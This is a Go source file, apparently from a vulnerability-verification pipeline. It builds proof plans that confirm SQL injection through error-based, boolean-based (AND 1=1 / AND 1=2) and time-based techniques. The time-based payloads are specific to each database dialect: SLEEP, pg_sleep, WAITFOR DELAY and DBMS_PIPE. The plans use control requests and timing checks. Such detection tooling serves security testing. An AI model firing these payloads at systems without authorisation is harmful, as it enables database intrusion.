package pipeline

import (
	"fmt"
	"strconv"
	"strings"
)

type sqliProbe struct {
	name    string
	payload string
	mutate  bool
	control bool
}

func sqliTechnique(c Candidate) string {
	raw := strings.ToLower(strings.TrimSpace(c.Hint["technique"]))
	raw = strings.NewReplacer("-", "_", " ", "_").Replace(raw)
	switch raw {
	case "", "error", "error_based", "errorbased":
		return "error"
	case "boolean", "bool", "boolean_blind", "blind_boolean":
		return "boolean"
	case "time", "time_based", "timebased", "time_blind", "blind_time", "blind":
		return "time"
	}
	return raw
}

func planSQLi(c Candidate) (ProofPlan, error) {
	switch sqliTechnique(c) {
	case "error":
		return planSQLiError(c)
	case "boolean":
		return planSQLiBoolean(c)
	case "time":
		return planSQLiTime(c)
	default:
		return ProofPlan{}, fmt.Errorf("unsupported sqli technique %q (want error, boolean, or time)", c.Hint["technique"])
	}
}

func planSQLiError(c Candidate) (ProofPlan, error) {
	payload := hintOr(c, "payload", "'")
	pos, err := positiveChain(c, payload)
	if err != nil {
		return ProofPlan{}, err
	}
	neg, err := negativeChain(c)
	if err != nil {
		return ProofPlan{}, err
	}
	return ProofPlan{
		Positive: pos,
		Negative: neg,
		PositiveChecks: []Check{
			{Kind: CheckBodyRegex, Value: sqlErrorPattern},
		},
		NegativeChecks: []Check{
			{Kind: CheckBodyNotRegex, Value: sqlErrorPattern},
		},
		Payload: payload,
		Summary: fmt.Sprintf("error-based SQLi payload %q at %s", payload, c.Point),
	}, nil
}

func planSQLiBoolean(c Candidate) (ProofPlan, error) {
	targetReq, steps, idx, err := sqliTargetRequest(c)
	if err != nil {
		return ProofPlan{}, err
	}
	orig, _, err := PointValue(targetReq, c.Point)
	if err != nil {
		return ProofPlan{}, fmt.Errorf("sqli boolean target value: %w", err)
	}
	quote, comment := sqliQuoteAndComment(c, orig)
	base := orig + quote
	truePayload := c.Hint["true_payload"]
	if truePayload == "" {
		truePayload = base + " AND 1=1" + comment
	}
	falsePayload := c.Hint["false_payload"]
	if falsePayload == "" {
		falsePayload = base + " AND 1=2" + comment
	}
	const trueName, falseName = "sqli-bool-true", "sqli-bool-false"
	pos, err := sqliProbeChain(c, steps, idx, []sqliProbe{
		{name: trueName, payload: truePayload, mutate: true},
		{name: falseName, payload: falsePayload, mutate: true},
	})
	if err != nil {
		return ProofPlan{}, err
	}
	neg, err := sqliProbeChain(c, steps, idx, []sqliProbe{
		{name: trueName, control: true},
		{name: falseName, control: true},
	})
	if err != nil {
		return ProofPlan{}, err
	}
	ignore := []string{truePayload, falsePayload}
	return ProofPlan{
		Positive: pos,
		Negative: neg,
		PositiveChecks: []Check{
			{Kind: CheckStatusEq, Value: "200", Step: trueName},
			{Kind: CheckStatusEq, Value: "200", Step: falseName},
			{Kind: CheckBodyDiffersFrom, Step: trueName, OtherStep: falseName, Ignore: ignore},
		},
		NegativeChecks: []Check{
			{Kind: CheckBodyEqualsFrom, Step: trueName, OtherStep: falseName, Ignore: ignore},
		},
		Payload: truePayload + " | " + falsePayload,
		Summary: fmt.Sprintf("boolean-based SQLi: true=%q false=%q at %s", truePayload, falsePayload, c.Point),
	}, nil
}

func planSQLiTime(c Candidate) (ProofPlan, error) {
	targetReq, steps, idx, err := sqliTargetRequest(c)
	if err != nil {
		return ProofPlan{}, err
	}
	orig, _, err := PointValue(targetReq, c.Point)
	if err != nil {
		return ProofPlan{}, fmt.Errorf("sqli time target value: %w", err)
	}
	delayMS := 1000
	if v := strings.TrimSpace(c.Hint["delay_ms"]); v != "" {
		n, err := strconv.Atoi(v)
		if err != nil || n <= 0 || n > 60000 {
			return ProofPlan{}, fmt.Errorf("sqli time: bad delay_ms %q (want 1..60000)", v)
		}
		delayMS = n
	}
	threshold := delayMS * 6 / 10
	if threshold < 50 {
		threshold = 50
	}
	if v := strings.TrimSpace(c.Hint["delay_threshold_ms"]); v != "" {
		n, err := strconv.Atoi(v)
		if err != nil || n <= 0 {
			return ProofPlan{}, fmt.Errorf("sqli time: bad delay_threshold_ms %q", v)
		}
		threshold = n
	}

	payload := c.Hint["time_payload"]
	if strings.TrimSpace(payload) == "" {
		payload = c.Hint["delay_payload"]
	}
	if strings.TrimSpace(payload) == "" {
		payload = ""
	}
	dialect := ""
	if payload == "" {
		dialect = sqliDialect(c)
		if dialect == "" {
			return ProofPlan{}, fmt.Errorf("sqli time: cannot infer SQL dialect from stack %q; set hint.dialect (sqlite, mysql, postgres, mssql, oracle) or hint.time_payload", c.Stack)
		}
		quote, comment := sqliQuoteAndComment(c, orig)
		base := orig + quote
		sec := formatSQLDelaySeconds(delayMS)
		switch dialect {
		case "sqlite":
			payload = base + " AND sleep(" + sec + ")" + comment
		case "mysql":
			payload = base + " AND SLEEP(" + sec + ")" + comment
		case "postgres":
			payload = base + " AND (SELECT 1 FROM pg_sleep(" + sec + ")) = 1" + comment
		case "mssql":
			payload = base + "; WAITFOR DELAY '" + mssqlDelay(delayMS) + "'" + comment
		case "oracle":
			seconds := (delayMS + 999) / 1000
			payload = base + " AND DBMS_PIPE.RECEIVE_MESSAGE('proofpipe', " + strconv.Itoa(seconds) + ") = 0" + comment
		default:
			return ProofPlan{}, fmt.Errorf("sqli time: unsupported dialect %q", dialect)
		}
	}
	if dialect == "" {
		dialect = "custom"
	}

	const baselineName, delayName = "sqli-time-baseline", "sqli-time-delay"
	pos, err := sqliProbeChain(c, steps, idx, []sqliProbe{
		{name: baselineName, control: true},
		{name: delayName, payload: payload, mutate: true},
	})
	if err != nil {
		return ProofPlan{}, err
	}
	neg, err := sqliProbeChain(c, steps, idx, []sqliProbe{
		{name: baselineName, control: true},
		{name: delayName, control: true},
	})
	if err != nil {
		return ProofPlan{}, err
	}
	thresholdStr := strconv.Itoa(threshold)
	return ProofPlan{
		Positive: pos,
		Negative: neg,
		PositiveChecks: []Check{
			{Kind: CheckStatusEq, Value: "200", Step: baselineName},
			{Kind: CheckStatusEq, Value: "200", Step: delayName},
			{Kind: CheckDurationDeltaGte, Value: thresholdStr, Step: delayName, OtherStep: baselineName},
		},
		NegativeChecks: []Check{
			{Kind: CheckDurationDeltaLt, Value: thresholdStr, Step: delayName, OtherStep: baselineName},
		},
		Payload: payload,
		Summary: fmt.Sprintf("%s time-based SQLi payload %q at %s (expect >= %dms delta)", dialect, payload, c.Point, threshold),
	}, nil
}

func sqliTargetRequest(c Candidate) (Request, []Step, int, error) {
	steps := effectiveSteps(c)
	idx, err := targetStepIndex(c, steps)
	if err != nil {
		return Request{}, nil, -1, err
	}
	return steps[idx].Request, steps, idx, nil
}

func sqliQuoteAndComment(c Candidate, orig string) (quote, comment string) {
	if raw, ok := c.Hint["quote"]; ok && strings.TrimSpace(raw) != "" {
		raw = strings.TrimSpace(raw)
		if strings.EqualFold(raw, "none") {
			quote = ""
		} else {
			quote = raw
		}
	} else if orig != "" {
		if _, err := strconv.ParseFloat(strings.TrimSpace(orig), 64); err == nil {
			quote = ""
		} else {
			quote = "'"
		}
	} else {
		quote = "'"
	}
	if raw, ok := c.Hint["comment"]; ok {
		comment = raw
	} else {
		comment = "-- "
	}
	return quote, comment
}

func sqliProbeChain(c Candidate, steps []Step, idx int, probes []sqliProbe) (Chain, error) {
	target := steps[idx]
	out := make([]Step, 0, len(steps)+len(probes)-1)
	out = append(out, cloneSteps(steps[:idx])...)
	for _, p := range probes {
		var req Request
		var err error
		switch {
		case p.mutate:
			req, err = SetPoint(target.Request, c.Point, p.payload, false)
		case p.control:
			req, err = controlRequest(target.Request, c.Point, c.Hint)
		default:
			req = cloneRequest(target.Request)
		}
		if err != nil {
			return Chain{}, err
		}
		st := Step{Name: p.name, Session: target.Session, Request: req}
		if len(target.Extract) > 0 {
			st.Extract = append([]Extract(nil), target.Extract...)
		}
		out = append(out, st)
	}
	if idx+1 < len(steps) {
		out = append(out, cloneSteps(steps[idx+1:])...)
	}
	return Chain{Steps: out}, nil
}

func sqliDialect(c Candidate) string {
	if raw := strings.ToLower(strings.TrimSpace(c.Hint["dialect"])); raw != "" {
		return sqliDialectName(raw)
	}
	return sqliDialectName(strings.ToLower(c.Stack))
}

func sqliDialectName(s string) string {
	switch {
	case strings.Contains(s, "sqlite"):
		return "sqlite"
	case strings.Contains(s, "postgres") || strings.Contains(s, "pgsql"):
		return "postgres"
	case strings.Contains(s, "mysql") || strings.Contains(s, "mariadb"):
		return "mysql"
	case strings.Contains(s, "mssql") || strings.Contains(s, "sqlserver") || strings.Contains(s, "sql server"):
		return "mssql"
	case strings.Contains(s, "oracle"):
		return "oracle"
	}
	return ""
}

func formatSQLDelaySeconds(delayMS int) string {
	s := strconv.FormatFloat(float64(delayMS)/1000, 'f', 3, 64)
	s = strings.TrimRight(s, "0")
	s = strings.TrimRight(s, ".")
	if s == "" {
		return "0"
	}
	return s
}

func mssqlDelay(delayMS int) string {
	h := delayMS / 3600000
	m := (delayMS / 60000) % 60
	s := (delayMS / 1000) % 60
	ms := delayMS % 1000
	return fmt.Sprintf("%02d:%02d:%02d.%03d", h, m, s, ms)
}
